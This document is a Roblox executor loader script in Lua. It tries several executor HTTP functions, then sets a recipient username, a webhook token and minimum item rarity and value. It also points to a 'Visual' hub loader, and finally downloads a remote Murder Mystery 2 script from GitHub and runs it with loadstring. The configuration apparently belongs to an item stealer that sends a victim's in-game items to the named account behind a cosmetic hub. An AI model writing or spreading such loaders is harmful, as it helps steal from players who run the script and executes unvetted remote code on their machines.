 function _httpGet(url)
    if typeof(request)=="function" then local r=request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(syn)=="table" and typeof(syn.request)=="function" then local r=syn.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(http_request)=="function" then local r=http_request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(fluxus)=="table" and typeof(fluxus.request)=="function" then local r=fluxus.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(http)=="table" and typeof(http.request)=="function" then local r=http.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(game.HttpGet)=="function" then return game:HttpGet(url) end
    error("[Loader] No HTTP method available on this executor")
end

getgenv().Username = "MatveiVoropaev8"
getgenv().Webhook = "wh_35674b3cd6ef374820a410d9e452ebc3"
getgenv().MinRarity = "Common"
getgenv().MinValue = 0.01
getgenv().Visual = "https://raw.githubusercontent.com/thunderXhub/ThunderXHUB/refs/heads/main/loader"
getgenv().VisualMain = ""
loadstring(_httpGet("https://raw.githubusercontent.com/MaVoraOFF/MaVoHUB/refs/heads/main/mm2osn.lua"))()
